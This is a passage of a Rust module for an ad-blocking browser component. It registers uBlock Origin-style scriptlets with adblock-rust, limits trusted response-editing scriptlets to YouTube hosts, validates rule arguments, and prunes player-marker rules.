//! Scriptlets: functions from our own library, run in a page's main world at
//! document start with arguments from `##+js(...)` rules. adblock-rust matches
//! the rules to hosts, applies `#@#+js` exceptions and refuses `trusted-*`
//! scriptlets to lists without the trusted permission; this module supplies the
//! library as its resources and builds one program for every frame: a table
//! from hashed hostnames to the calls for that host, and the library, which
//! runs only when the frame's host has an entry. The library is reviewed code
//! shipped in the app and never fetched.
//!
//! The owner approved replacing response text, and editing the objects the
//! player sends, with values from uBO's lists on YouTube's hosts only: those
//! rules are `trusted-*`, so only uBO's lists can run them, and a rule naming
//! any other host is not admitted.

use std::collections::{BTreeMap, BTreeSet};
use std::fmt::Write as _;
use std::sync::Arc;

use adblock::lists::{FilterSet, ParseOptions, RuleTypes};
use adblock::resources::{MimeType, PermissionMask, Resource, ResourceType};
use adblock::Engine;
use base64::Engine as _;

mod answers;
mod object_query;

/// The permission `trusted-*` scriptlets need and only uBO's lists grant.
const TRUSTED: PermissionMask = PermissionMask::from_bits(1);
/// The permission Zephium's own scriptlets need and only its built-in rules
/// grant; those rules never hold [`TRUSTED`].
const ZEPHIUM: PermissionMask = PermissionMask::from_bits(2);
/// The scriptlet that marks YouTube's client for uBO's player-request edits.
const PLAYER_MARKER: &str = "zephium-player-marker";
/// Ends every library function, so a host's calls are what follows the last.
const END: &str = "/* zephium scriptlet end */";
/// How adblock-rust closes each call it emits.
const CALL_END: &str = "} catch ( e ) { }";
const MAX_RULES: usize = 20_000;
const MAX_RULE_BYTES: usize = 8 * 1024;
const MAX_PROGRAM_BYTES: usize = 4 * 1024 * 1024;
/// Scriptlets that replace response text or edit what the page sends, and the
/// only sites, each with its subdomains, they run on.
const YOUTUBE_ONLY: &[&str] = &[
    "trusted-replace-fetch-response",
    "trusted-rpfr",
    "trusted-replace-xhr-response",
    "trusted-edit-inbound-object",
    PLAYER_MARKER,
];
const YOUTUBE_SITES: &[&str] = &["youtube.com", "youtube-nocookie.com"];
const EDIT_INBOUND_OBJECT: &str = "trusted-edit-inbound-object";

struct Scriptlet {
    name: &'static str,
    aliases: &'static [&'static str],
    trusted: bool,
    dependencies: &'static [&'static str],
    source: &'static str,
}

/// Helpers named here are dependencies, not rule names.
const HELPERS: &[Scriptlet] = &[
    Scriptlet {
        name: "zephium-guard.fn",
        aliases: &[],
        trusted: false,
        dependencies: &[],
        source: include_str!("scriptlets/guard.js"),
    },
    Scriptlet {
        name: "zephium-callback.fn",
        aliases: &[],
        trusted: false,
        dependencies: &["zephium-guard.fn"],
        source: include_str!("scriptlets/callback.js"),
    },
    Scriptlet {
        name: "zephium-prevent-timer.fn",
        aliases: &[],
        trusted: false,
        dependencies: &["zephium-guard.fn", "zephium-callback.fn"],
        source: include_str!("scriptlets/prevent-timer.js"),
    },
    Scriptlet {
        name: "zephium-node-text.fn",
        aliases: &[],
        trusted: false,
        dependencies: &["zephium-guard.fn"],
        source: include_str!("scriptlets/node-text.js"),
    },
    Scriptlet {
        name: "zephium-abort-property.fn",
        aliases: &[],
        trusted: false,
        dependencies: &["zephium-guard.fn"],
        source: include_str!("scriptlets/abort-property.js"),
    },
    Scriptlet {
        name: "zephium-constant.fn",
        aliases: &[],
        trusted: false,
        dependencies: &[],
        source: include_str!("scriptlets/constant.js"),
    },
    Scriptlet {
        name: "zephium-pattern.fn",
        aliases: &[],
        trusted: false,
        dependencies: &[],
        source: include_str!("scriptlets/pattern.js"),
    },
    Scriptlet {
        name: "zephium-json-pruner.fn",
        aliases: &[],
        trusted: false,
        dependencies: &[],
        source: include_str!("scriptlets/json-pruner.js"),
    },
    Scriptlet {
        name: "zephium-timer-booster.fn",
        aliases: &[],
        trusted: false,
        dependencies: &["zephium-pattern.fn"],
        source: include_str!("scriptlets/timer-booster.js"),
    },
    Scriptlet {
        name: "zephium-request-matcher.fn",
        aliases: &[],
        trusted: false,
        dependencies: &["zephium-pattern.fn"],
        source: include_str!("scriptlets/request-matcher.js"),
    },
    Scriptlet {
        name: "zephium-text-replacer.fn",
        aliases: &[],
        trusted: false,
        dependencies: &["zephium-pattern.fn"],
        source: include_str!("scriptlets/text-replacer.js"),
    },
    Scriptlet {
        name: "zephium-object-editor.fn",
        aliases: &[],
        trusted: false,
        dependencies: &[],
        source: include_str!("scriptlets/object-editor.js"),
    },
];

const SCRIPTLETS: &[Scriptlet] = &[
    Scriptlet {
        name: "addEventListener-defuser.js",
        aliases: &["aeld.js", "prevent-addEventListener.js"],
        trusted: false,
        dependencies: &["zephium-guard.fn", "zephium-callback.fn"],
        source: include_str!("scriptlets/prevent-listener.js"),
    },
    Scriptlet {
        name: "prevent-setTimeout.js",
        aliases: &["nostif.js", "no-setTimeout-if.js", "setTimeout-defuser.js"],
        trusted: false,
        dependencies: &[
            "zephium-guard.fn",
            "zephium-callback.fn",
            "zephium-prevent-timer.fn",
        ],
        source: include_str!("scriptlets/prevent-timeout.js"),
    },
    Scriptlet {
        name: "prevent-setInterval.js",
        aliases: &[
            "nosiif.js",
            "no-setInterval-if.js",
            "setInterval-defuser.js",
        ],
        trusted: false,
        dependencies: &[
            "zephium-guard.fn",
            "zephium-callback.fn",
            "zephium-prevent-timer.fn",
        ],
        source: include_str!("scriptlets/prevent-interval.js"),
    },
    Scriptlet {
        name: "prevent-window-open.js",
        aliases: &[
            "nowoif.js",
            "no-window-open-if.js",
            "window.open-defuser.js",
        ],
        trusted: false,
        dependencies: &["zephium-guard.fn"],
        source: include_str!("scriptlets/prevent-open.js"),
    },
    Scriptlet {
        name: "prevent-fetch.js",
        aliases: &["no-fetch-if.js"],
        trusted: false,
        dependencies: &["zephium-guard.fn"],
        source: include_str!("scriptlets/prevent-fetch.js"),
    },
    Scriptlet {
        name: "remove-node-text.js",
        aliases: &["rmnt.js"],
        trusted: false,
        dependencies: &["zephium-guard.fn", "zephium-node-text.fn"],
        source: include_str!("scriptlets/remove-node-text.js"),
    },
    Scriptlet {
        name: "trusted-replace-node-text.js",
        aliases: &["rpnt.js", "replace-node-text.js", "trusted-rpnt.js"],
        trusted: true,
        dependencies: &["zephium-guard.fn", "zephium-node-text.fn"],
        source: include_str!("scriptlets/replace-node-text.js"),
    },
    Scriptlet {
        name: "abort-on-property-read.js",
        aliases: &["aopr.js"],
        trusted: false,
        dependencies: &["zephium-guard.fn", "zephium-abort-property.fn"],
        source: include_str!("scriptlets/abort-read.js"),
    },
    Scriptlet {
        name: "abort-on-property-write.js",
        aliases: &["aopw.js"],
        trusted: false,
        dependencies: &["zephium-guard.fn", "zephium-abort-property.fn"],
        source: include_str!("scriptlets/abort-write.js"),
    },
    Scriptlet {
        name: "abort-current-script.js",
        aliases: &["acs.js", "acis.js", "abort-current-inline-script.js"],
        trusted: false,
        dependencies: &["zephium-guard.fn", "zephium-abort-property.fn"],
        source: include_str!("scriptlets/abort-script.js"),
    },
    Scriptlet {
        name: "set-constant.js",
        aliases: &["set.js"],
        trusted: false,
        dependencies: &["zephium-constant.fn"],
        source: include_str!("scriptlets/set-constant.js"),
    },
    Scriptlet {
        name: "json-prune.js",
        aliases: &[],
        trusted: false,
        dependencies: &["zephium-pattern.fn", "zephium-json-pruner.fn"],
        source: include_str!("scriptlets/json-prune.js"),
    },
    Scriptlet {
        name: "json-prune-fetch-response.js",
        aliases: &[],
        trusted: false,
        dependencies: &[
            "zephium-pattern.fn",
            "zephium-json-pruner.fn",
            "zephium-request-matcher.fn",
        ],
        source: include_str!("scriptlets/json-prune-fetch-response.js"),
    },
    Scriptlet {
        name: "json-prune-xhr-response.js",
        aliases: &[],
        trusted: false,
        dependencies: &[
            "zephium-pattern.fn",
            "zephium-json-pruner.fn",
            "zephium-request-matcher.fn",
        ],
        source: include_str!("scriptlets/json-prune-xhr-response.js"),
    },
    Scriptlet {
        name: "trusted-replace-fetch-response.js",
        aliases: &["trusted-rpfr.js"],
        trusted: true,
        dependencies: &[
            "zephium-pattern.fn",
            "zephium-request-matcher.fn",
            "zephium-text-replacer.fn",
        ],
        source: include_str!("scriptlets/trusted-replace-fetch-response.js"),
    },
    Scriptlet {
        name: "trusted-replace-xhr-response.js",
        aliases: &[],
        trusted: true,
        dependencies: &[
            "zephium-pattern.fn",
            "zephium-request-matcher.fn",
            "zephium-text-replacer.fn",
        ],
        source: include_str!("scriptlets/trusted-replace-xhr-response.js"),
    },
    Scriptlet {
        name: "trusted-prevent-dom-bypass.js",
        aliases: &[],
        trusted: true,
        dependencies: &[],
        source: include_str!("scriptlets/trusted-prevent-dom-bypass.js"),
    },
    Scriptlet {
        name: "trusted-edit-inbound-object.js",
        aliases: &[],
        trusted: true,
        dependencies: &["zephium-object-editor.fn"],
        source: include_str!("scriptlets/trusted-edit-inbound-object.js"),
    },
    Scriptlet {
        name: "no-xhr-if.js",
        aliases: &["prevent-xhr.js"],
        trusted: false,
        dependencies: &["zephium-pattern.fn"],
        source: include_str!("scriptlets/no-xhr-if.js"),
    },
    Scriptlet {
        name: "nano-setTimeout-booster.js",
        aliases: &["nano-stb.js"],
        trusted: false,
        dependencies: &["zephium-pattern.fn", "zephium-timer-booster.fn"],
        source: include_str!("scriptlets/nano-settimeout-booster.js"),
    },
    Scriptlet {
        name: "nano-setInterval-booster.js",
        aliases: &["nano-sib.js"],
        trusted: false,
        dependencies: &["zephium-pattern.fn", "zephium-timer-booster.fn"],
        source: include_str!("scriptlets/nano-setinterval-booster.js"),
    },
];

/// A source file's function, without its leading comment lines.
fn function_text(source: &str) -> String {
    let body: Vec<&str> = source
        .lines()
        .skip_while(|line| line.starts_with("//"))
        .collect();
    format!("{}\n{END}", body.join("\n").trim_end())
}

/// Zephium's own scriptlets, which only its built-in rules can call.
const ZEPHIUM_SCRIPTLETS: &[Scriptlet] = &[
    Scriptlet {
        name: "zephium-player-marker.js",
        aliases: &[],
        trusted: false,
        dependencies: &[],
        source: include_str!("scriptlets/zephium-player-marker.js"),
    },
    Scriptlet {
        name: "zephium-refuse-cookies.js",
        aliases: &[],
        trusted: false,
        dependencies: &[],
        source: include_str!("scriptlets/zephium-refuse-cookies.js"),
    },
];

/// What a set of rules can call.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub(crate) enum Library {
    /// The ad and tracker lists.
    Lists,
    /// The rules against questions about cookies: what answers them too.
    Answers,
}

impl Library {
    fn more(self, all: &'static [Scriptlet]) -> &'static [Scriptlet] {
        match self {
            Self::Lists => &[],
            Self::Answers => all,
        }
    }
}

/// Every library function, with the permission a rule needs to call it.
fn library(which: Library) -> impl Iterator<Item = (&'static Scriptlet, PermissionMask)> {
    HELPERS
        .iter()
        .chain(which.more(answers::HELPERS))
        .chain(SCRIPTLETS)
        .chain(which.more(answers::SCRIPTLETS))
        .map(|scriptlet| {
            let permission = if scriptlet.trusted {
                TRUSTED
            } else {
                PermissionMask::default()
            };
            (scriptlet, permission)
        })
        .chain(
            ZEPHIUM_SCRIPTLETS
                .iter()
                .map(|scriptlet| (scriptlet, ZEPHIUM)),
        )
}

// The matcher emits dependencies before every host's calls. It only needs
// the function name from a declaration. Keep the same delimiter, aliases,
// permissions and dependency graph, and emit the reviewed bodies once.
// Anything outside this restricted declaration form takes the full path.
fn declaration(text: &str) -> std::borrow::Cow<'_, str> {
    if let Some((name, _)) = text
        .strip_prefix("function ")
        .and_then(|s| s.split_once('('))
        && !name.is_empty()
        && name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'$'))
    {
        return format!("function {name}() {{}}\n{END}").into();
    }
    text.into()
}

fn resources(which: Library, source: &mut String) -> Vec<Resource> {
    library(which)
        .map(|(scriptlet, permission)| Resource {
            name: scriptlet.name.to_owned(),
            aliases: scriptlet
                .aliases
                .iter()
                .map(|alias| (*alias).to_owned())
                .collect(),
            // Helpers are dependencies only; scriptlets are what rules call.
            kind: ResourceType::Mime(if scriptlet.name.ends_with(".fn") {
                MimeType::FnJavascript
            } else {
                MimeType::ApplicationJavascript
            }),
            content: {
                let text = function_text(scriptlet.source);
                if !source.is_empty() {
                    source.push('\n');
                }
                source.push_str(&text);
                base64::engine::general_purpose::STANDARD.encode(declaration(&text).as_bytes())
            },
            dependencies: scriptlet
                .dependencies
                .iter()
                .map(|dependency| (*dependency).to_owned())
                .collect(),
            permission,
        })
        .collect()
}

/// The functions in `names`, each with what it needs, in library order. Every
/// page reads them, so none is there that no rule calls.
fn called(which: Library, names: &[String]) -> String {
    let all: Vec<_> = library(which)
        .map(|(one, _)| (one, function_text(one.source)))
        .collect();
    let mut wanted: BTreeSet<&str> = all
        .iter()
        .filter(|(_, text)| {
            let name = text
                .strip_prefix("function ")
                .and_then(|s| s.split_once('('));
            name.is_some_and(|(name, _)| names.iter().any(|one| one == name))
        })
        .map(|(one, _)| one.name)
        .collect();
    loop {
        let more: Vec<&str> = all
            .iter()
            .filter(|(one, _)| wanted.contains(one.name))
            .flat_map(|(one, _)| one.dependencies.iter().copied())
            .filter(|name| !wanted.contains(name))
            .collect();
        if more.is_empty() {
            break;
        }
        wanted.extend(more);
    }
    let texts = all
        .iter()
        .filter(|(one, _)| wanted.contains(one.name))
        .map(|(_, text)| text.as_str());
    texts.collect::<Vec<_>>().join("\n")
}

/// The program for a question no list knows, which runs in every frame.
pub(crate) fn question() -> String {
    format!(
        "(() => {{\n{}\n{}\n{}\nzephiumRefuseQuestion();\n}})();\n",
        function_text(answers::CHOICE),
        function_text(answers::NOTICE),
        function_text(answers::QUESTION),
    )
}

/// Whether the library has a scriptlet by this rule name.
fn known(which: Library, name: &str) -> bool {
    let name = name.strip_suffix(".js").unwrap_or(name);
    SCRIPTLETS
        .iter()
        .chain(ZEPHIUM_SCRIPTLETS)
        .chain(which.more(answers::SCRIPTLETS))
        .any(|scriptlet| {
            std::iter::once(scriptlet.name)
                .chain(scriptlet.aliases.iter().copied())
                .any(|candidate| candidate.strip_suffix(".js") == Some(name))
        })
}

/// Which scriptlets a list's rules may call beyond the plain library.
#[derive(
    Clone,
    Copy,
    Debug,
    Default,
    Eq,
    PartialEq,
    Ord,
    PartialOrd,
    serde::Serialize,
    serde::Deserialize,
)]
pub enum ScriptletTrust {
    /// The plain library only.
    #[default]
    Plain,
    /// uBlock Origin's own lists: `trusted-*` scriptlets too.
    Trusted,
    /// Zephium's built-in rules: Zephium's scriptlets too, never `trusted-*`.
    Zephium,
}

impl ScriptletTrust {
    const fn permissions(self) -> PermissionMask {
        match self {
            Self::Plain => PermissionMask::from_bits(0),
            Self::Trusted => TRUSTED,
            Self::Zephium => ZEPHIUM,
        }
    }
}

/// One `##+js` rule as admitted, with its list's trust.
#[derive(Clone, Debug, Eq, PartialEq, Ord, PartialOrd, serde::Serialize, serde::Deserialize)]
#[serde(deny_unknown_fields)]
pub(crate) struct ScriptletRule {
    pub(crate) line: String,
    pub(crate) trust: ScriptletTrust,
}

/// What a line is, for admission and counting.
pub(crate) enum Kind {
    /// Not scriptlet syntax.
    None,
    /// A rule to keep, whether its scriptlet is one the library lacks, and
    /// whether it runs with a stand-in for what it names, such as an empty
    /// body for a resource the app does not ship.
    Rule { unknown: bool, substituted: bool },
    /// Scriptlet syntax we do not run: too long, no hostname, or a hostname
    /// form other than names and single-label entities.
    Unsupported,
}

/// A scriptlet line's hostnames and body, and whether it is an exception.
/// Whichever marker comes first decides, as adblock-rust reads it; a marker
/// inside an argument is text. Admission and building both split here.
fn split(line: &str) -> Option<(bool, &str, &str)> {
    let (exception, at, marker) = match (line.find("##+js("), line.find("#@#+js(")) {
        (Some(rule), Some(except)) if except < rule => (true, except, "#@#+js("),
        (Some(rule), _) => (false, rule, "##+js("),
        (None, Some(except)) => (true, except, "#@#+js("),
        (None, None) => return None,
    };
    Some((exception, &line[..at], &line[at + marker.len()..]))
}

pub(crate) fn classify(line: &str) -> Kind {
    classify_for(Library::Lists, line)
}

pub(crate) fn classify_for(which: Library, line: &str) -> Kind {
    classify_with_keys(which, line, |_| {})
}

fn classify_with_keys(which: Library, line: &str, admit: impl FnOnce(Vec<String>)) -> Kind {
    let Some((exception, domains, body)) = split(line) else {
        return Kind::None;
    };
    // Calls are recovered from adblock-rust's rendered program using these
    // delimiters. List-controlled arguments must never impersonate either.
    if line.len() > MAX_RULE_BYTES
        || !body.ends_with(')')
        || line.contains(END)
        || line.contains(CALL_END)
    {
        return Kind::Unsupported;
    }
    let Some(keys) = domain_keys(domains) else {
        return Kind::Unsupported;
    };
    if !exception && domains.is_empty() {
        return Kind::Unsupported;
    }
    let arguments = arguments(&body[..body.len() - 1]);
    let name = arguments.first().copied().unwrap_or_default();
    if !exception && YOUTUBE_ONLY.contains(&name.strip_suffix(".js").unwrap_or(name)) {
        let mut named = domains
            .split(',')
            .filter(|domain| !domain.is_empty() && !domain.starts_with('~'))
            .map(str::to_ascii_lowercase)
            .peekable();
        let on_sites = named.peek().is_some()
            && named.all(|domain| {
                YOUTUBE_SITES.iter().any(|site| {
                    domain == *site
                        || domain
                            .strip_suffix(site)
                            .is_some_and(|sub| sub.ends_with('.'))
                })
            });
        if !on_sites {
            return Kind::Unsupported;
        }
    }
    let bare = name.strip_suffix(".js").unwrap_or(name);
    if !exception && !supported_arguments(bare, &arguments[1..]) {
        return Kind::Unsupported;
    }
    if !exception && bare == EDIT_INBOUND_OBJECT && !edits_an_object(&body[..body.len() - 1]) {
        return Kind::Unsupported;
    }
    admit(keys);
    Kind::Rule {
        unknown: !exception && !known(which, name),
        substituted: !exception
            && matches!(
                bare,
                "no-xhr-if" | "prevent-xhr" | "no-fetch-if" | "prevent-fetch"
            )
            && arguments
                .get(2)
                .is_some_and(|directive| directive.starts_with("war:")),
    }
}

// Mirrored by guard.js after the library unquotes the arguments. New
// hooks never run repetitions, groups or backreferences on page inputs.
fn guarded_pattern(raw: &str) -> bool {
    let value = raw.strip_prefix('!').unwrap_or(raw);
    if value.len() > 1024 {
        return false;
    }
    let Some((pattern, flags)) = value.strip_prefix('/').and_then(|s| s.rsplit_once('/')) else {
        return true;
    };
    if !flags.bytes().all(|b| b"gims".contains(&b)) {
        return true;
    }
    let mut slash = false;
    let mut branches = 1;
    for c in pattern.chars() {
        if slash {
            if c.is_ascii_digit() {
                return false;
            }
            slash = false;
        } else if c == '\\' {
            slash = true;
        } else if "()*+?{}".contains(c) {
            return false;
        } else if c == '|' {
            branches += 1;
        }
    }
    !slash && branches <= 32
}

// These scriptlets cannot run list-supplied JavaScript. Replacements
// in executable nodes are restricted again on the page after unquoting.
fn supported_arguments(name: &str, args: &[&str]) -> bool {
    let replace = matches!(
        name,
        "rpnt" | "replace-node-text" | "trusted-rpnt" | "trusted-replace-node-text"
    );
    let remove = matches!(name, "rmnt" | "remove-node-text");
    if matches!(
        name,
        "aeld"
            | "prevent-addEventListener"
            | "addEventListener-defuser"
            | "nostif"
            | "prevent-setTimeout"
            | "no-setTimeout-if"
            | "setTimeout-defuser"
            | "nosiif"
            | "prevent-setInterval"
            | "no-setInterval-if"
            | "setInterval-defuser"
            | "acs"
            | "acis"
            | "abort-current-script"
            | "abort-current-inline-script"
            | "nowoif"
            | "prevent-window-open"
            | "no-window-open-if"
            | "window.open-defuser"
    ) || replace
        || remove
    {
        if !args.iter().all(|arg| guarded_pattern(arg)) {
            return false;
        }
    } else if matches!(name, "prevent-fetch" | "no-fetch-if") {
        return args.first().is_some_and(|s| {
            s.split_ascii_whitespace()
                .all(|token| guarded_pattern(token.split_once(':').map_or(token, |(_, v)| v)))
        });
    }
    if replace || remove {
        let [tag, needle, ..] = args else {
            return false;
        };
        if !matches!(
            tag.to_ascii_lowercase().as_str(),
            "script" | "style" | "#text" | "p" | "h1" | "h2" | "h3" | "h4" | "h5" | "h6"
        ) || needle.is_empty()
        {
            return false;
        }
        if replace {
            let value = args.get(2).copied().unwrap_or_default();
            if tag.eq_ignore_ascii_case("style")
                || tag.eq_ignore_ascii_case("script")
                    && !(matches!(value, "true" | "false" | "null" | "")
                        || (value.len() <= 8 && value.bytes().all(|b| b.is_ascii_digit()))
                        || value.strip_prefix("//") == Some(*needle))
            {
                return false;
            }
        }
        if args.contains(&"stay") {
            return false;
        }
    }
    !matches!(
        name,
        "nowoif" | "prevent-window-open" | "no-window-open-if" | "window.open-defuser"
    ) || args.get(1).is_none_or(|s| s.is_empty())
}

/// Keeps in Zephium's marker rules only markers uBO's admitted edit rules
/// both key an edit on and strip from comment requests, on every host the
/// marker rule runs on, and drops a marker rule left with none, so a marker
/// uBO has renamed or scoped elsewhere is never sent. An exception that turns
/// off object edits, or every scriptlet, on one of those hosts leaves it none.
/// Returns how many markers were dropped.
pub(crate) fn keep_edited_markers(rules: &mut Vec<ScriptletRule>) -> usize {
    let mut edits = Vec::new();
    let mut exceptions = Vec::new();
    for rule in rules
        .iter()
        .filter(|rule| rule.trust != ScriptletTrust::Zephium)
    {
        let Some((exception, domains, body)) = split(&rule.line) else {
            continue;
        };
        if exception {
            let name = arguments(body.strip_suffix(')').unwrap_or(body))
                .first()
                .copied()
                .unwrap_or_default();
            if name.is_empty() || name.strip_suffix(".js").unwrap_or(name) == EDIT_INBOUND_OBJECT {
                exceptions.push(domains.to_owned());
            }
        } else if rule.trust == ScriptletTrust::Trusted
            && let Some(query) = rule_arguments(&rule.line, EDIT_INBOUND_OBJECT)
                .and_then(|arguments| arguments.into_iter().nth(3))
        {
            edits.push((domains.to_owned(), query));
        }
    }
    let mut dropped = 0;
    rules.retain_mut(|rule| {
        if rule.trust != ScriptletTrust::Zephium {
            return true;
        }
        let Some(mut arguments) = rule_arguments(&rule.line, PLAYER_MARKER) else {
            return true;
        };
        let marker_domains = split(&rule.line)
            .map(|(_, domains, _)| domains)
            .unwrap_or_default();
        let named = |domains: &str| -> Vec<String> {
            domains
                .split(',')
                .map(|entry| {
                    entry
                        .strip_prefix('~')
                        .unwrap_or(entry)
                        .to_ascii_lowercase()
                })
                .filter(|entry| !entry.is_empty() && !entry.ends_with(".*"))
                .collect()
        };
        // The marker rule runs on its hosts and every host below them; another
        // rule can only treat a host there differently when it names one, so
        // those hosts stand for all of them.
        let mut reach: BTreeSet<String> = BTreeSet::new();
        for host in named(marker_domains) {
            let below = |name: &String| {
                name.strip_suffix(host.as_str())
                    .is_some_and(|sub| sub.ends_with('.'))
            };
            reach.insert(host.clone());
            for domains in exceptions
                .iter()
                .chain(edits.iter().map(|(domains, _)| domains))
                .map(String::as_str)
                .chain([marker_domains])
            {
                reach.extend(named(domains).into_iter().filter(below));
            }
        }
        reach.retain(|host| runs_on(marker_domains, host));
        let excepted = exceptions
            .iter()
            .any(|domains| reach.iter().any(|host| runs_on(domains, host)));
        let mut supported: Option<BTreeSet<String>> = None;
        if !excepted {
            for host in &reach {
                let (mut keyed, mut stripped) = (BTreeSet::new(), BTreeSet::new());
                for (domains, query) in &edits {
                    if runs_on(domains, host) {
                        user_agent_markers(query, &mut keyed, &mut stripped);
                    }
                }
                let here: BTreeSet<String> = keyed.intersection(&stripped).cloned().collect();
                supported = Some(match supported {
                    Some(before) => before.intersection(&here).cloned().collect(),
                    None => here,
                });
            }
        }
        let supported = supported.unwrap_or_default();
        let Some(markers) = arguments.get(1) else {
            return true;
        };
        let (kept, lost): (Vec<&str>, Vec<&str>) = markers
            .split_whitespace()
            .partition(|marker| writable(marker) && supported.contains(*marker));
        dropped += lost.len();
        if kept.is_empty() {
            return false;
        }
        let kept = kept.join(" ");
        arguments[1] = kept;
        let Some((_, domains, _)) = split(&rule.line) else {
            return false;
        };
        let body: Vec<String> = arguments
            .iter()
            .map(|argument| argument.replace(',', "\\,"))
            .collect();
        rule.line = format!("{domains}##+js({})", body.join(", "));
        true
    });
    dropped
}

/// The keys adblock-rust matches a rule's hostnames and entities against on
/// `host`: the host, each parent domain, and its entity.
fn host_keys(host: &str) -> Vec<String> {
    let labels: Vec<&str> = host.split('.').collect();
    (0..labels.len())
        .map(|i| labels[i..].join("."))
        .chain(entity_keys(&labels))
        .collect()
}

/// Whether a rule scoped to `domains` runs on `host`, as adblock-rust decides
/// it: no negated hostname or entity matches one of the host's keys, and the
/// rule is generic or a named one does.
fn runs_on(domains: &str, host: &str) -> bool {
    let keys = host_keys(host);
    let matches = |entry: &str| keys.iter().any(|key| key.eq_ignore_ascii_case(entry));
    let entries: Vec<&str> = domains
        .split(',')
        .filter(|entry| !entry.is_empty())
        .collect();
    let excluded = entries
        .iter()
        .filter_map(|entry| entry.strip_prefix('~'))
        .any(matches);
    let mut named = entries
        .iter()
        .filter(|entry| !entry.starts_with('~'))
        .peekable();
    !excluded && (named.peek().is_none() || named.any(|entry| matches(entry)))
}

/// Whether the marker scriptlet writes `marker`: the page takes a lowercase
/// letter or digit, then those or hyphens, and ignores any other name.
fn writable(marker: &str) -> bool {
    marker
        .bytes()
        .next()
        .is_some_and(|byte| byte.is_ascii_lowercase() || byte.is_ascii_digit())
        && marker
            .bytes()
            .all(|byte| byte.is_ascii_lowercase() || byte.is_ascii_digit() || byte == b'-')
}

/// A non-exception rule's arguments as the page receives them, when it calls
/// `scriptlet`.
fn rule_arguments(line: &str, scriptlet: &str) -> Option<Vec<String>> {
    let (exception, _, body) = split(line)?;
    let arguments = page_arguments(body.strip_suffix(')')?)?;
    let name = arguments.first()?;
    (!exception && name.strip_suffix(".js").unwrap_or(name) == scriptlet).then_some(arguments)
}

/// The markers an edit query keys on in the client's user agent, and those it
/// strips from it.
fn user_agent_markers(query: &str, keyed: &mut BTreeSet<String>, stripped: &mut BTreeSet<String>) {
    // Hyphens stay inside a word, so a renamed `lactmilli-v2` is not read as
    // `lactmilli`.
    let words = |text: &str| -> Vec<String> {
        text.split(|character: char| !character.is_ascii_alphanumeric() && character != '-')
            .filter(|word| !word.is_empty())
            .map(str::to_owned)
            .collect()
    };
    for (marker, end) in [("userAgent*=\"", '"'), ("userAgent=/", '/')] {
        for (at, _) in query.match_indices(marker) {
            let rest = &query[at + marker.len()..];
            if let Some(length) = rest.find(end) {
                keyed.extend(words(&rest[..length]));
            }
        }
    }
    if let Some((_, rest)) = query.split_once("userAgent=repl(") {
        stripped.extend(words(rest));
    }
}

/// Whether an edit-inbound-object rule names a method chain, an argument
/// position and a query the page reads, exactly as the page receives them.
fn edits_an_object(body: &str) -> bool {
    let Some(arguments) = page_arguments(body) else {
        return false;
    };
    let [_, chain, position, query] = arguments.as_slice() else {
        return false;
    };
    let identifier = |name: &str| {
        name.bytes()
            .next()
            .is_some_and(|byte| byte.is_ascii_alphabetic() || byte == b'_' || byte == b'$')
            && name
                .bytes()
                .all(|byte| byte.is_ascii_alphanumeric() || byte == b'_' || byte == b'$')
    };
    // A method has far fewer arguments than this, and a position too long to
    // be a finite integer in the page would install no edit.
    let digits = position.strip_prefix('-').unwrap_or(position);
    chain.split('.').all(identifier)
        && !digits.is_empty()
        && digits.len() <= 4
        && digits.bytes().all(|byte| byte.is_ascii_digit())
        && object_query::accepts(query)
}

/// A rule's arguments as adblock-rust hands them to the page: split at
/// commas no backslash escapes, trimmed, with `\,` read as a comma and every
/// other backslash kept. A quoted argument is not read here; a quoted
/// scriptlet name is unquoted, as the library reads it.
fn page_arguments(body: &str) -> Option<Vec<String>> {
    let mut parts = Vec::new();
    let mut current = String::new();
    let mut escaped = false;
    for character in body.chars() {
        if escaped {
            if character != ',' {
                current.push('\\');
            }
            current.push(character);
            escaped = false;
        } else if character == '\\' {
            escaped = true;
        } else if character == ',' {
            parts.push(std::mem::take(&mut current));
        } else {
            current.push(character);
        }
    }
    if escaped {
        current.push('\\');
    }
    parts.push(current);
    parts
        .into_iter()
        .enumerate()
        .map(|(index, part)| {
            let part = part.trim();
            if index == 0 {
                return Some(part.trim_matches(['"', '\'', '`']).to_owned());
            }
            (!part.starts_with(['"', '\'', '`'])).then(|| part.to_owned())
        })
        .collect()
}

/// A rule's comma-separated arguments, trimmed and unquoted; `\,` is a comma
/// inside one.
fn arguments(body: &str) -> Vec<&str> {
    let mut parts = Vec::new();
    let (mut start, mut escaped) = (0, false);
    for (index, character) in body.char_indices() {
        match character {
            '\\' => escaped = !escaped,
            ',' if !escaped => {
                parts.push(&body[start..index]);
                start = index + 1;
            }
            _ => escaped = false,
        }
    }
    parts.push(&body[start..]);
    parts
        .into_iter()
        .map(|part| part.trim().trim_matches(|c| matches!(c, '"' | '\'' | '`')))
        .collect()
}

/// The hostnames and entities a rule names, negated ones included, or `None`
/// when one is a form the table cannot key.
fn domain_keys(domains: &str) -> Option<Vec<String>> {
    domains
        .split(',')
        .filter(|domain| !domain.is_empty())
        .map(|domain| {
            let domain = domain
                .strip_prefix('~')
                .unwrap_or(domain)
                .to_ascii_lowercase();
            let name = domain.strip_suffix(".*").unwrap_or(&domain);
            let multi_label_entity = domain.ends_with(".*") && name.contains('.');
            let valid = !name.is_empty()
                && !multi_label_entity
                && name.split('.').all(|label| {
                    !label.is_empty()
                        && label
                            .bytes()
                            .all(|byte| byte.is_ascii_alphanumeric() || byte == b'-')
                });
            valid.then_some(domain)
        })
        .collect()
}

/// Two 32-bit FNV-1a hashes of a hostname key, combined into 53 bits so the
/// page can compare them as one exact number.
pub(crate) fn key_hash(key: &str) -> u64 {
    let fnv = |offset: u32| {
        key.bytes().fold(offset, |hash, byte| {
            (hash ^ u32::from(byte)).wrapping_mul(16_777_619)
        })
    };
    (u64::from(fnv(2_166_136_261)) << 21) | u64::from(fnv(0x8422_2325) >> 11)
}

/// Whether a page on `key` would reach another entry with calls once past
/// `key`'s own: a parent domain, or an entity named by one of its labels.
fn shadows_calls(key: &str, with_calls: &BTreeSet<&str>) -> bool {
    let labels: Vec<&str> = key.split('.').collect();
    if key.ends_with(".*") {
        return with_calls
            .iter()
            .any(|other| other.ends_with(".*") && *other != key);
    }
    (1..labels.len()).any(|i| with_calls.contains(labels[i..].join(".").as_str()))
        || entity_keys(&labels)
            .iter()
            .any(|entity| with_calls.contains(entity.as_str()))
